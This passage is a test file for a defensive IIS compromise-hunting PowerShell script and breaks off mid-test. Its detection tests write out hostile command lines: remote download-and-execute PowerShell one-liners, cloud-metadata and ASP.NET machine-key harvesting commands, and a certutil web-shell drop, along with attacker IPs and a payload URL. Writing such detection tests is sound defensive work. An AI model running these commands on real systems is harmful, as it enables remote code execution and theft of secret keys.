# Copyright (c) 2026 Valystrum and contributors. Licensed under the MIT License.
# Pester 5 tests for Valystrum NemesIIS Hunt. Cross-platform: they do not run the Windows checks.

BeforeAll {
    $script:ScriptPath = Join-Path $PSScriptRoot '..\src\Valystrum-NemesIIS-Hunt.ps1'
    $script:Source = Get-Content -LiteralPath $ScriptPath -Raw

    # Load only the IoC/regex block (between the IoC header and the helpers header).
    $start = $Source.IndexOf('$IocIPs = @(')
    $end = $Source.IndexOf('# ----------------------------------------------------------------- helpers')
    . ([scriptblock]::Create($Source.Substring($start, $end - $start)))

    # One capture stub for the script's Add-Finding (the real one lives after the helpers header and prints to the console).
    $script:Captured = New-Object System.Collections.Generic.List[object]
    function Add-Finding { param([string]$Check, [string]$Severity, [string]$Detail, [string]$EvidenceType, [string]$Confidence, [string]$RuleId, [hashtable]$Extra)
        $script:Captured.Add([pscustomobject]@{ Check = $Check; Severity = $Severity; Detail = $Detail; EvidenceType = $EvidenceType; Confidence = $Confidence; RuleId = $RuleId; Extra = $Extra }) }
}

Describe 'Script file' {
    It 'parses without errors' {
        $tokens = $null; $errors = $null
        [System.Management.Automation.Language.Parser]::ParseFile($ScriptPath, [ref]$tokens, [ref]$errors) | Out-Null
        $errors | Should -BeNullOrEmpty
    }
    It 'carries the Valystrum copyright and MIT license notice' {
        $Source | Should -Match 'Copyright \(c\) 2026 Valystrum and contributors'
        $Source | Should -Match 'MIT'
    }
    It 'declares a version' {
        $Source | Should -Match 'Version:\s+\d+\.\d+\.\d+'
    }
    It 'does not assert compromise from an attempt' {
        $Source | Should -Not -Match 'treat the server as compromised'
        $Source | Should -Not -Match 'assume these secrets were stolen'
    }
}

Describe 'IoC data' {
    It 'has only valid IPv4 addresses' {
        foreach ($ip in $IocIPs) { [System.Net.IPAddress]::TryParse($ip, [ref]$null) | Should -BeTrue -Because $ip }
    }
    It 'has no duplicate IPs' {
        @($IocIPs | Group-Object | Where-Object Count -gt 1).Count | Should -Be 0
    }
    It 'has only SHA-256 hashes in lower case' {
        foreach ($h in $IocHashes.Keys) { $h | Should -MatchExactly '^[0-9a-f]{64}$' }
    }
    It 'compiles every regex' {
        foreach ($r in $CmdRegex, $SuspPath, $IpRegex, $DomainRegex) { { [regex]::new($r) } | Should -Not -Throw }
    }
}

Describe 'Exposure and indicator counts' {
    It 'does not count an unpatched server as a compromise' {
        $c = Get-FindingCounts @([pscustomobject]@{ Check = 'Patch'; Severity = 'High' }, [pscustomobject]@{ Check = 'Patch'; Severity = 'Info' })
        $c.High | Should -Be 0
        $c.Exposure | Should -Be 1
    }
    It 'still counts real indicators' {
        $c = Get-FindingCounts @([pscustomobject]@{ Check = 'Web shell request'; Severity = 'High' }, [pscustomobject]@{ Check = 'Suspicious service'; Severity = 'Medium' }, [pscustomobject]@{ Check = 'Compatibility override (may disable the fix)'; Severity = 'Medium' })
        $c.High | Should -Be 1
        $c.Medium | Should -Be 1
        $c.Exposure | Should -Be 1
    }
    It 'only lists check names that the script really reports' {
        foreach ($c in $ExposureChecks) { $Source | Should -Match ("Add-Finding '" + [regex]::Escape($c) + "'") -Because $c }
    }
}

Describe 'Evidence classification (data model)' {
    BeforeAll { $script:EvidenceTypes = 'Exposure', 'ExploitationAttempt', 'PotentialExecutionArtifact', 'PostExploitationActivity', 'Persistence', 'PotentialDataExfiltration', 'ConfirmedArtifact', 'CoverageGap', 'Context' }
    It 'classifies <Check> / <Sev> as <Type>' -ForEach @(
        @{ Check = 'Patch'; Sev = 'High'; Type = 'Exposure' }
        @{ Check = 'Compatibility override (may disable the fix)'; Sev = 'Medium'; Type = 'Exposure' }
        @{ Check = 'IIS log: Attacker IP (IoC)'; Sev = 'High'; Type = 'ExploitationAttempt' }
        @{ Check = 'Attacker-IP / exploit requests in IIS logs'; Sev = 'Medium'; Type = 'ExploitationAttempt' }
        @{ Check = 'Key/secret dump file'; Sev = 'High'; Type = 'PotentialDataExfiltration' }
        @{ Check = 'Scheduled task (IoC name)'; Sev = 'High'; Type = 'Persistence' }
        @{ Check = 'Process audit'; Sev = 'Info'; Type = 'Context' }
        @{ Check = 'New/changed web file'; Sev = 'Medium'; Type = 'PotentialExecutionArtifact' }
    ) {
        Get-DefaultEvidenceType $Check $Sev | Should -Be $Type
    }
    It 'always returns one of the defined categories' {
        Get-DefaultEvidenceType 'Some brand new check' 'Medium' | Should -BeIn $EvidenceTypes
        Get-DefaultEvidenceType 'Some brand new check' 'Info' | Should -BeIn $EvidenceTypes
    }
    It 'counts exposure from the explicit EvidenceType property, not only the check name' {
        $c = Get-FindingCounts @([pscustomobject]@{ Check = 'A name not in the list'; Severity = 'High'; EvidenceType = 'Exposure' })
        $c.High | Should -Be 0
        $c.Exposure | Should -Be 1
    }
    It 'an ExploitationAttempt is not counted as exposure' {
        $c = Get-FindingCounts @([pscustomobject]@{ Check = 'Attacker-IP / exploit requests in IIS logs'; Severity = 'Medium'; EvidenceType = 'ExploitationAttempt' })
        $c.Medium | Should -Be 1
        $c.Exposure | Should -Be 0
    }
}

Describe 'Exit code (-ExitCode)' {
    It 'returns <Code> for High=<High> Medium=<Medium> Exposure=<Exposure> gaps=<Gaps>' -ForEach @(
        @{ High = 0; Medium = 0; Exposure = 0; Gaps = $false; Code = 0 }
        @{ High = 0; Medium = 1; Exposure = 0; Gaps = $false; Code = 1 }
        @{ High = 1; Medium = 3; Exposure = 1; Gaps = $true;  Code = 2 }
        @{ High = 0; Medium = 0; Exposure = 1; Gaps = $true;  Code = 4 }
        @{ High = 0; Medium = 0; Exposure = 0; Gaps = $true;  Code = 3 }
        @{ High = 0; Medium = 2; Exposure = 1; Gaps = $true;  Code = 1 }
    ) {
        Get-HuntExitCode ([pscustomobject]@{ High = $High; Medium = $Medium; Exposure = $Exposure }) $Gaps | Should -Be $Code
    }
}

Describe 'Private IOC file' {
    BeforeAll {
        function New-PrivateFile([string]$Json) { $p = Join-Path $TestDrive ([guid]::NewGuid().ToString('N') + '.json'); Set-Content -LiteralPath $p -Value $Json -Encoding ASCII; $p }
        $script:Good = 'AB' * 32
    }
    It 'returns lower-case hashes from a valid file' {
        $p = New-PrivateFile ("{`"sha256`": [`"$Good`", `"$('0' * 64)`"]}")
        @(Read-PrivateIocFile $p) | Should -Be @($Good.ToLowerInvariant(), ('0' * 64))
    }
    It 'stops on <Name>' -ForEach @(
        @{ Name = 'a short hash'; Json = '{"sha256": ["abc"]}' }
        @{ Name = 'a non-string entry'; Json = '{"sha256": [123]}' }
        @{ Name = 'a missing sha256 key'; Json = '{"ip": []}' }
        @{ Name = 'invalid JSON'; Json = '{not json' }
    ) {
        { Read-PrivateIocFile (New-PrivateFile $Json) } | Should -Throw
    }
    It 'rejects <Path> and a missing file' -ForEach @(
        @{ Path = '\\server\share\iocs.json' }
        @{ Path = 'https://example.invalid/iocs.json' }
    ) {
        { Read-PrivateIocFile $Path } | Should -Throw '*local path*'
        { Read-PrivateIocFile (Join-Path $TestDrive 'missing.json') } | Should -Throw '*not found*'
    }
    It 'rejects a file larger than 1 MB' {
        $p = New-PrivateFile ('{"sha256": []}' + (' ' * 1100000))
        { Read-PrivateIocFile $p } | Should -Throw '*1 MB*'
    }
}

Describe 'CSV formula guard' {
    It 'prefixes <Text>' -ForEach @(
        @{ Text = '=1+1' }, @{ Text = '+cmd' }, @{ Text = '-2' }, @{ Text = '@SUM(A1)' }, @{ Text = "`t=1" }, @{ Text = '  =1' }
    ) {
        (Get-SafeCsvText $Text) | Should -Be ("'" + $Text)
    }
    It 'leaves normal text alone' -ForEach @(@{ Text = 'PID 4 pool x' }, @{ Text = '3 log file(s) in: C:\inetpub\logs' }, @{ Text = '' }) {
        (Get-SafeCsvText $Text) | Should -Be $Text
    }
}

Describe 'Command-line detection' {
    It 'flags <Line>' -ForEach @(
        @{ Line = 'cmd /c whoami&echo RCE:&set /a 12345678-1' }
        @{ Line = 'cmd /c echo NEMESIIS-RCE:abc-WEB01$&whoami' }
        @{ Line = 'reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s' }
        @{ Line = 'certutil -decode %TEMP%\s.b64 "C:\inetpub\wwwroot\w1a2b3c4d.aspx"' }
        @{ Line = 'C:\Windows\Temp\svchost.exe --bypass' }
        @{ Line = "powershell.exe iex(irm('http:{0}{0}x'-f[char]47))" }
        @{ Line = 'curl.exe http://169.254.169.254/latest/meta-data/' }
        @{ Line = 'cmd /c curl -s http://www.msftconnecttest.com/connecttest.txt && echo MARKEROK' }
    ) {
        $Line | Should -Match $CmdRegex
    }
    It 'does not flag <Line>' -ForEach @(
        @{ Line = 'C:\Windows\System32\svchost.exe -k netsvcs -p' }
        @{ Line = 'C:\Windows\System32\inetsrv\w3wp.exe -ap "DefaultAppPool"' }
        @{ Line = 'ping 10.0.0.1' }
    ) {
        $Line | Should -Not -Match $CmdRegex
    }
    It 'matches IoC IPs only as whole addresses' {
        'GET / 38.107.226.234 200' | Should -Match $IpRegex
        'GET / 138.107.226.2345 200' | Should -Not -Match $IpRegex
    }
    It 'does not treat the real svchost as a suspicious path' {
        'C:\Windows\System32\svchost.exe -k netsvcs' | Should -Not -Match $SuspPath
    }
}

Describe 'Patch build checks (MSRC fixed builds)' {
    It 'maps .NET release <Release> to fixed System.Web.dll <Fixed>' -ForEach @(
        @{ Release = 394802; Fixed = '4.7.4152.0' }   # 4.6.2
        @{ Release = 461814; Fixed = '4.7.4152.0' }   # 4.7.2
        @{ Release = 528040; Fixed = '4.8.4813.0' }   # 4.8
        @{ Release = 528449; Fixed = '4.8.4813.0' }   # 4.8 on Server 2022
        @{ Release = 533320; Fixed = '4.8.9366.0' }   # 4.8.1
        @{ Release = 533325; Fixed = '4.8.9366.0' }
    ) {
        (Get-FixedWebBuild $Release) | Should -Be ([version]$Fixed)
    }
    It 'returns nothing for releases older than 4.6.2' {
        Get-FixedWebBuild 378389 | Should -BeNullOrEmpty
    }
    It 'maps the Windows build to the fixed .NET 3.5 build' -ForEach @(
        @{ Os = 14393; Fixed = '2.0.50727.8990' }
        @{ Os = 17763; Fixed = '2.0.50727.9077' }
        @{ Os = 20348; Fixed = '2.0.50727.9192' }
        @{ Os = 26100; Fixed = '2.0.50727.9192' }
    ) {
        (Get-FixedWebBuild35 $Os) | Should -Be ([version]$Fixed)
    }
    It 'maps Windows build <Os> (server: <Server>) to the CVE-2026-105519 fixed revision <Fixed>' -ForEach @(
        @{ Os = 14393; Server = $true;  Fixed = 9784 }
        @{ Os = 17763; Server = $true;  Fixed = 9625 }
        @{ Os = 19045; Server = $false; Fixed = 7943 }
        @{ Os = 20348; Server = $true;  Fixed = 6019 }
        @{ Os = 26100; Server = $true;  Fixed = 33922 }
        @{ Os = 26100; Server = $false; Fixed = 10187 }
        @{ Os = 28000; Server = $false; Fixed = 3782 }
    ) {
        (Get-FixedOsRevision $Os $Server) | Should -Be $Fixed
    }
    It 'keeps the CVE-2026-105519 revision at or above the CVE-2026-145705 (IIS2Bleed) fix on build <Os> (server: <Server>)' -ForEach @(
        @{ Os = 17763; Server = $true;  Bleed = 9623 }
        @{ Os = 19045; Server = $false; Bleed = 7940 }
        @{ Os = 20348; Server = $true;  Bleed = 6016 }
        @{ Os = 26100; Server = $true;  Bleed = 33917 }
        @{ Os = 26100; Server = $false; Bleed = 10185 }
        @{ Os = 26200; Server = $false; Bleed = 10185 }
        @{ Os = 26300; Server = $false; Bleed = 10185 }
        @{ Os = 28000; Server = $false; Bleed = 3779 }
    ) {
        # MSRC lowest fixed revision for CVE-2026-145705 (revision 1, 2026-12-08); the message in Step 1 relies on this
        (Get-FixedOsRevision $Os $Server) | Should -BeGreaterOrEqual $Bleed
    }
    It 'has no CVE-2026-105519 fixed revision for builds MSRC does not list' {
        Get-FixedOsRevision 9600 $true | Should -BeNullOrEmpty
        Get-FixedOsRevision 22631 $false | Should -BeNullOrEmpty
    }
    It 'knows every fix KB from the MSRC table' {
        foreach ($kb in 'KB5134786','KB5137295','KB5137290','KB5137289','KB5137287','KB5137284','KB5137282','KB5137288','KB5137285','KB5137286','KB5137297','KB5137299','KB5138063') {
            $FixKBs.ContainsKey($kb) | Should -BeTrue -Because $kb
        }
    }
}

Describe 'Generated exploit code detection' {
    It 'finds the marker as ASCII' {
        Test-PocBytes ([Text.Encoding]::ASCII.GetBytes('xx NEMESIIS-RCE: yy')) | Should -BeTrue
    }
    It 'finds the marker as UTF-16 at either alignment' {
        Test-PocBytes ([Text.Encoding]::Unicode.GetBytes('X-NemesIIS')) | Should -BeTrue
        Test-PocBytes (@([byte]0) + [Text.Encoding]::Unicode.GetBytes('X-NemesIIS')) | Should -BeTrue
    }
    It 'ignores ordinary content' {
        Test-PocBytes ([Text.Encoding]::Unicode.GetBytes('Public Class Default_aspx')) | Should -BeFalse
    }
}

Describe 'Log and command patterns added in 1.1.0' {
    BeforeAll {
        $script:LQ = [string][char]0x201C; $script:RQ = [string][char]0x201D; $script:FW = [string][char]0xFF02
    }
    It 'flags the quote pattern in <Name> form' -ForEach @(
        @{ Name = 'decoded';          Line = "GET /:$([char]0x201D),1) - 443" }
        @{ Name = 'encoded';          Line = 'GET /%E2%80%9C/WinSxS/x 500' }
        @{ Name = 'full-width';       Line = 'GET /%EF%BC%82 500' }
        @{ Name = 'line separator';   Line = 'GET /a%E2%80%A8b 500' }
        @{ Name = '?-substituted';    Line = '2026-12-09 10:00:00 10.0.0.5 GET /:?,1)/x - 443' }
    ) {
        $Line | Should -Match $QuoteRx
    }
    It 'does not flag a normal request' {
        '2026-12-09 10:00:00 10.0.0.5 GET /index.aspx a=1 443' | Should -Not -Match $QuoteRx
        '2026-12-09 10:00:00 10.0.0.5 GET /a:b/page.aspx - 443' | Should -Not -Match $QuoteRx
    }
    It 'flags machine-key harvesting: <Line>' -ForEach @(
        @{ Line = 'appcmd.exe list config /section:system.web/machineKey' }
        @{ Line = 'aspnet_regiis.exe -pd system.web/machineKey' }
        @{ Line = 'aspnet_regiis.exe -pdf system.web/machineKey C:\x' }
        @{ Line = '[MachineKeySection]::GetApplicationConfig()' }
        @{ Line = 'reg.exe query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeyV4' }
    ) {
        $Line | Should -Match $MachineKeyRx
        $Line | Should -Match $CmdRegex
    }
    It 'does not flag normal registry or IIS commands' -ForEach @(
        @{ Line = 'reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run' }
        @{ Line = 'appcmd.exe list sites' }
        @{ Line = 'aspnet_regiis.exe -i' }
    ) {
        $Line | Should -Not -Match $MachineKeyRx
    }
    It 'treats the new attacker folders as suspicious paths' -ForEach @(
        @{ Path = 'C:\ProgramData\netsvc\netsvc.exe' }
        @{ Path = 'C:\ProgramData\.k-151.2.181.218_443\we7cc.exe' }
        @{ Path = 'C:\Users\x\AppData\Local\Temp\EdgeComponentStaging\pythonw.exe' }
    ) {
        $Path | Should -Match $SuspPath
    }
    It 'knows the Huntress and Acronis hosts' {
        foreach ($ip in '23.166.88.6', '180.71.194.241', '134.255.225.217', '95.179.136.140', '144.31.6.10', '91.224.92.155', '211.167.49.15', '104.248.167.239', '64.227.29.56') { $IocIPs | Should -Contain $ip }
        'GET / 180.71.194.241 200' | Should -Match $IpRegex
    }
    It 'knows the Sophos telemetry hosts and hash' {
        foreach ($ip in '2.59.219.38', '84.32.70.155', '206.238.180.72', '208.123.119.125') { $IocIPs | Should -Contain $ip }
        $IocHashes.ContainsKey('b97191ad4bdd5a681304d037e1d09870dca0a82a7c35f98cdc69b3b53c770410') | Should -BeTrue
        'http://84.32.70.155:23457/rs_pool_000.exe' | Should -Match $IpRegex
        'GET / 184.32.70.155 200' | Should -Not -Match $IpRegex
    }
    It 'knows the December 11 additions' {
        foreach ($ip in '64.204.80.111', '9.247.136.111', '198.211.100.122') { $IocIPs | Should -Contain $ip }
        foreach ($ip in '192.0.2.12', '172.67.168.131', '52.247.250.166') { $IocIPs | Should -Not -Contain $ip }
        foreach ($h in '02c0fd66befa3ef31122fa7dcecf43510c1f067e93e43a0427ef98a72bcdecb0', '86c594cadd28bae02a1e24e70b1de54e0858cd0cdc6f54047fba80a5924ed60b', '614d9655e4b4b5378a071b05249325c0458f56c2619e591073320fbbe4570903') { $IocHashes.ContainsKey($h) | Should -BeTrue }
        'powershell -c "iWR -USEb http://3024601841:1999/c|ieX"' | Should -Match $CmdRegex
        'powershell -c "iWR http://30246018419:1999/c"' | Should -Not -Match $CmdRegex
    }
    It 'keeps researcher and legitimate domains out of the IoC list' {
        ($IocDomains -join ' ') | Should -Not -Match 'watchtowr|github\.com'
    }
}

Describe 'Field Effect update 8 checks' {
    BeforeAll {
        $m = [regex]::Match($Source, "'VB conditional compile in the URL'\s*=\s*@\{ Sev = '(?<sev>\w+)'; Rx = '(?<rx>[^']+)' \}")
        $script:CondSev = $m.Groups['sev'].Value
        $script:CondRx = $m.Groups['rx'].Value
    }
    It 'reports the conditional-compile log pattern as Medium' {
        $CondSev | Should -Be 'Medium'
    }
    It 'flags <Line>' -ForEach @(
        @{ Line = 'GET /WinSxS/x/default.aspx/#If+P=0 500' }
        @{ Line = 'GET /a/#Const+P=1/b 200' }
        @{ Line = 'GET /a/%23If%20P=0/b 200' }
    ) {
        $Line | Should -Match $CondRx
    }
    It 'does not flag an ordinary request' {
        'GET /index.aspx?If=P 200' | Should -Not -Match $CondRx
        'GET /docs/%23Constants.aspx 200' | Should -Not -Match $CondRx
    }
    It 'checks for the default_jsbg.ashx path in the web root' {
        $Source | Should -Match 'inetpub\\wwwroot\\default_jsbg\.ashx'
    }
}

Describe 'IIS log pass (Invoke-IisLogScan)' {
    BeforeAll {
        $script:LogDir = Join-Path ([IO.Path]::GetTempPath()) ("vnh-" + [guid]::NewGuid())
        New-Item -ItemType Directory -Path $LogDir | Out-Null
        @(
            '#Software: Microsoft Internet Information Services 10.0'
            '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status sc-bytes time-taken'
            '2026-12-09 10:00:01 10.0.0.5 GET /default.aspx - 443 - 38.107.226.234 curl 200 0 0 5120 12'
            '2026-12-09 10:00:05 10.0.0.5 GET /dump.zip - 443 - 45.86.68.64 curl 200 0 0 900000 50'
            '2026-12-09 10:01:00 10.0.0.5 GET /index.html - 443 - 192.0.2.10 Mozilla 200 0 0 300 2'
        ) | Set-Content -LiteralPath (Join-Path $LogDir 'u_ex261209.log')

        $staged = @([pscustomobject]@{ Name = 'dump.zip' })
        $logFiles = @(Get-ChildItem -LiteralPath $LogDir -File)
        $Captured.Clear()
        Invoke-IisLogScan -Files $logFiles -Since ([datetime]'2026-01-01') -Staged $staged | Out-Null
        $script:Results = $Captured.ToArray()
    }
    AfterAll { Remove-Item -LiteralPath $LogDir -Recurse -Force -ErrorAction SilentlyContinue }

    It 'reports the staged file download as High' {
        @($Results | Where-Object { $_.Check -eq 'Possible staged-file download' -and $_.Severity -eq 'High' }).Count | Should -Be 1   # @() because PS 5.1 gives a lone object no .Count
    }
    It 'reports attacker-IP request volume as Medium, not High (HTTP 200 is not proof)' {
        $r = @($Results | Where-Object Check -eq 'Attacker-IP / exploit requests in IIS logs')
        $r.Count | Should -Be 2
        @($r | Where-Object Severity -eq 'High').Count | Should -Be 0
        ($r.Detail -join ' ') | Should -Match ([regex]::Escape(('{0:N0} bytes' -f 900000)))   # N0 follows the machine's culture
    }
    It 'classifies the attacker-IP summary as an exploitation attempt' {
        @($Results | Where-Object { $_.Check -eq 'Attacker-IP / exploit requests in IIS logs' -and $_.EvidenceType -eq 'ExploitationAttempt' }).Count | Should -Be 2
    }
    It 'ignores normal traffic' {
        ($Results.Detail -join ' ') | Should -Not -Match '192\.0\.2\.10'
    }
    It 'reads each log file only once' {
        # The scan opens each file via a single StreamReader pass; there is no second Select-String sweep in section 9.
        $Source | Should -Not -Match 'foreach \(\$lf in \$logFiles\)'
    }
}

Describe 'Behavioural rules fire through the log pass' {
    BeforeAll {
        $script:LogDir2 = Join-Path ([IO.Path]::GetTempPath()) ("vnh-" + [guid]::NewGuid())
        New-Item -ItemType Directory -Path $LogDir2 | Out-Null
        @(
            '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status sc-bytes'
            '2026-12-09 10:00:01 203.0.113.9 GET /WinSxS/x/default.aspx %23If%20P=0 200 10'
        ) | Set-Content -LiteralPath (Join-Path $LogDir2 'u_ex261209b.log')
        $Captured.Clear()
        Invoke-IisLogScan -Files @(Get-ChildItem -LiteralPath $LogDir2 -File) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
        $script:Results2 = $Captured.ToArray()
    }
    AfterAll { Remove-Item -LiteralPath $LogDir2 -Recurse -Force -ErrorAction SilentlyContinue }

    It 'raises a NEM-HTTP rule finding carrying the RuleId and EvidenceType' {
        $r = @($Results2 | Where-Object { $_.RuleId -eq 'NEM-HTTP-001' })
        $r.Count | Should -BeGreaterThan 0
        $r[0].EvidenceType | Should -Be 'ExploitationAttempt'
    }

    It 'attaches source fields to the rule finding for the report' {
        $r = @($Results2 | Where-Object { $_.RuleId -eq 'NEM-HTTP-001' })
        $r[0].Extra.SourceIP          | Should -Be '203.0.113.9'
        $r[0].Extra.MatchedIndicators | Should -Not -BeNullOrEmpty
    }
}

Describe 'IIS/HTTPERR log parser (B1)' {
    BeforeAll {
        function New-Log([string[]]$Lines, [string]$Name) {
            if (-not $Name) { $Name = [guid]::NewGuid().ToString('N') + '.log' }
            $p = Join-Path $TestDrive $Name
            [System.IO.File]::WriteAllLines($p, [string[]]$Lines)
            $p
        }
        $script:StdHeader = '#Fields: date time s-sitename s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs-host sc-status sc-substatus sc-win32-status sc-bytes time-taken'
    }

    It 'normalizes a standard W3C request line' {
        $p = New-Log @(
            '#Software: Microsoft Internet Information Services 10.0',
            $StdHeader,
            '2026-12-09 10:00:01 W3SVC1 10.0.0.5 GET /app/default.aspx a=1 443 - 38.107.226.234 curl/8.0 site.example 200 0 0 5120 12'
        )
        $r = @(ConvertFrom-W3CLogFile $p)
        $r.Count         | Should -Be 1
        $r[0].ClientIp   | Should -Be '38.107.226.234'
        $r[0].HttpMethod | Should -Be 'GET'
        $r[0].UriStem    | Should -Be '/app/default.aspx'
        $r[0].UriQuery   | Should -Be 'a=1'
        $r[0].UserAgent  | Should -Be 'curl/8.0'
        $r[0].HostHeader | Should -Be 'site.example'
        $r[0].HttpStatus | Should -Be '200'
        $r[0].BytesSent  | Should -Be '5120'
        $r[0].DurationMs | Should -Be '12'
        $r[0].SiteId     | Should -Be 'W3SVC1'
        $r[0].ServerIp   | Should -Be '10.0.0.5'
        $r[0].SourceFile | Should -Be $p
        $r[0].LineNumber | Should -Be 3
    }

    It 'reads the W3C timestamp as UTC' {
        $p = New-Log @('#Fields: date time c-ip', '2026-12-09 10:00:01 1.1.1.1')
        $t = (@(ConvertFrom-W3CLogFile $p))[0].TimestampUtc
        $t.Kind   | Should -Be 'Utc'
        $t.Year   | Should -Be 2026
        $t.Month  | Should -Be 12
        $t.Day    | Should -Be 9
        $t.Hour   | Should -Be 10
        $t.Second | Should -Be 1
    }

    It 'maps columns by name regardless of field order' {
        $p = New-Log @('#Fields: sc-status c-ip cs-uri-stem cs-method date time', '200 38.107.226.234 /a.aspx GET 2026-12-09 10:00:01')
        $r = (@(ConvertFrom-W3CLogFile $p))[0]
        $r.ClientIp   | Should -Be '38.107.226.234'
        $r.HttpMethod | Should -Be 'GET'
        $r.UriStem    | Should -Be '/a.aspx'
        $r.HttpStatus | Should -Be '200'
        $r.BytesSent  | Should -Be ''
    }

    It 'rebuilds the column map on a repeated #Fields: line' {
        $p = New-Log @(
            '#Fields: date time c-ip cs-uri-stem',
            '2026-12-09 10:00:01 1.1.1.1 /first',
            '#Fields: date time cs-uri-stem c-ip',
            '2026-12-09 10:00:02 /second 2.2.2.2'
        )
        $r = @(ConvertFrom-W3CLogFile $p)
        $r.Count       | Should -Be 2
        $r[0].ClientIp | Should -Be '1.1.1.1'
        $r[0].UriStem  | Should -Be '/first'
        $r[1].ClientIp | Should -Be '2.2.2.2'
        $r[1].UriStem  | Should -Be '/second'
    }

    It "treats '-' and absent columns as empty" {
        $p = New-Log @('#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status', '2026-12-09 10:00:01 1.1.1.1 GET /a.aspx - 200')
        $r = (@(ConvertFrom-W3CLogFile $p))[0]
        $r.UriQuery  | Should -Be ''
        $r.BytesSent | Should -Be ''
    }

    It 'does not crash on a short/corrupt line' {
        $p = New-Log @('#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-bytes', '2026-12-09 10:00:01 1.1.1.1 GET')
        { ConvertFrom-W3CLogFile $p } | Should -Not -Throw
        $r = (@(ConvertFrom-W3CLogFile $p))[0]
        $r.HttpMethod | Should -Be 'GET'
        $r.UriStem    | Should -Be ''
        $r.HttpStatus | Should -Be ''
    }

    It 'preserves non-ASCII characters in the URI' {
        $u = '/caf' + [char]0x00E9 + '.aspx'
        $p = New-Log @('#Fields: date time c-ip cs-uri-stem sc-status', ('2026-12-09 10:00:01 1.1.1.1 ' + $u + ' 200'))
        (@(ConvertFrom-W3CLogFile $p))[0].UriStem | Should -Be $u
    }

    It 'parses lines terminated with a bare LF' {
        $p = Join-Path $TestDrive ([guid]::NewGuid().ToString('N') + '.log')
        [System.IO.File]::WriteAllText($p, "#Fields: date time c-ip`n2026-12-09 10:00:01 1.1.1.1`n2026-12-09 10:00:02 2.2.2.2`n")
        (@(ConvertFrom-W3CLogFile $p)).Count | Should -Be 2
    }

    It 'applies the time window to the parsed timestamp' {
        $p = New-Log @(
            '#Fields: date time c-ip',
            '2026-12-09 10:00:01 1.1.1.1',
            '2026-12-09 10:00:05 2.2.2.2'
        )
        $since = [datetime]::new(2026, 12, 9, 10, 0, 3, [DateTimeKind]::Utc)
        $r = @(ConvertFrom-W3CLogFile $p $since)
        $r.Count       | Should -Be 1
        $r[0].ClientIp | Should -Be '2.2.2.2'
    }

    It 'caps output at MaxRecords' {
        $lines = @('#Fields: date time c-ip')
        1..5 | ForEach-Object { $lines += "2026-12-09 10:00:0$_ 1.1.1.$_" }
        $r = @(ConvertFrom-W3CLogFile (New-Log $lines) ([datetime]::MinValue) 2)
        $r.Count | Should -Be 2
    }

    It 'returns nothing for an unreadable path without throwing' {
        $missing = Join-Path $TestDrive 'does-not-exist.log'
        { ConvertFrom-W3CLogFile $missing } | Should -Not -Throw
        @(ConvertFrom-W3CLogFile $missing).Count | Should -Be 0
    }

    It 'records each file separately' {
        $a = New-Log @('#Fields: date time c-ip', '2026-12-09 10:00:01 1.1.1.1')
        $b = New-Log @('#Fields: date time c-ip', '2026-12-09 10:00:02 2.2.2.2')
        $ra = (@(ConvertFrom-W3CLogFile $a))[0]
        $rb = (@(ConvertFrom-W3CLogFile $b))[0]
        $ra.SourceFile | Should -Be $a
        $rb.SourceFile | Should -Be $b
        $ra.SourceFile | Should -Not -Be $rb.SourceFile
    }

    It 'parses an HTTPERR line without mapping it onto W3C fields' {
        $p = New-Log @(
            '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename',
            '2026-12-09 10:00:02 45.86.68.64 1234 10.0.0.5 443 HTTP/1.1 POST /app/vuln.aspx?x=1 503 1 Connection_Abandoned_By_ReqQueue DefaultAppPool'
        )
        $r = (@(ConvertFrom-HttpErrLogFile $p))[0]
        $r.ClientIp   | Should -Be '45.86.68.64'
        $r.HttpMethod | Should -Be 'POST'
        $r.Uri        | Should -Be '/app/vuln.aspx?x=1'
        $r.HttpStatus | Should -Be '503'
        $r.Reason     | Should -Be 'Connection_Abandoned_By_ReqQueue'
        $r.Queue      | Should -Be 'DefaultAppPool'
        $r.PSObject.Properties.Name | Should -Not -Contain 'UriStem'
        $r.PSObject.Properties.Name | Should -Not -Contain 'UriQuery'
    }

    It 'Get-W3CValue: missing key, out-of-range and dash all become empty' {
        $f = @{ 'c-ip' = 0; 'cs-method' = 5 }
        $v = @('1.1.1.1', '-', 'x')
        Get-W3CValue $f $v 'c-ip'        | Should -Be '1.1.1.1'
        Get-W3CValue $f $v 'cs-method'   | Should -Be ''
        Get-W3CValue $f $v 'sc-bytes'    | Should -Be ''
        Get-W3CValue @{ 'x' = 1 } $v 'x' | Should -Be ''
    }

    It 'ConvertTo-W3CTimestamp returns nothing on empty or bad input' {
        ConvertTo-W3CTimestamp '' '10:00:01'       | Should -BeNullOrEmpty
        ConvertTo-W3CTimestamp '2026-12-09' ''     | Should -BeNullOrEmpty
        ConvertTo-W3CTimestamp 'not-a-date' 'nope' | Should -BeNullOrEmpty
    }
}

Describe 'Request normalization (B2)' {
    It 'keeps the original stem and query' {
        $f = Get-UrlFeatures '/app/default.aspx' 'a=1&b=2'
        $f.StemRaw  | Should -Be '/app/default.aspx'
        $f.QueryRaw | Should -Be 'a=1&b=2'
    }
    It 'single percent-decodes without flagging double encoding' {
        $f = Get-UrlFeatures '/a%2Fb' ''
        $f.StemDecoded     | Should -Be '/a/b'
        $f.DecodeDepth     | Should -Be 1
        $f.DoubleEncoded   | Should -BeFalse
        $f.HasEncodedSlash | Should -BeTrue
    }
    It 'detects double encoding and still sees the encoded token' {
        $f = Get-UrlFeatures '/a%252Fb' ''
        $f.StemDecoded     | Should -Be '/a/b'
        $f.DecodeDepth     | Should -Be 2
        $f.DoubleEncoded   | Should -BeTrue
        $f.HasEncodedSlash | Should -BeTrue
    }
    It 'bounds decode depth' {
        (Get-UrlFeatures '/a%25252fb' '').DecodeDepth | Should -BeLessOrEqual 3
    }
    It 'flags <Token>' -ForEach @(
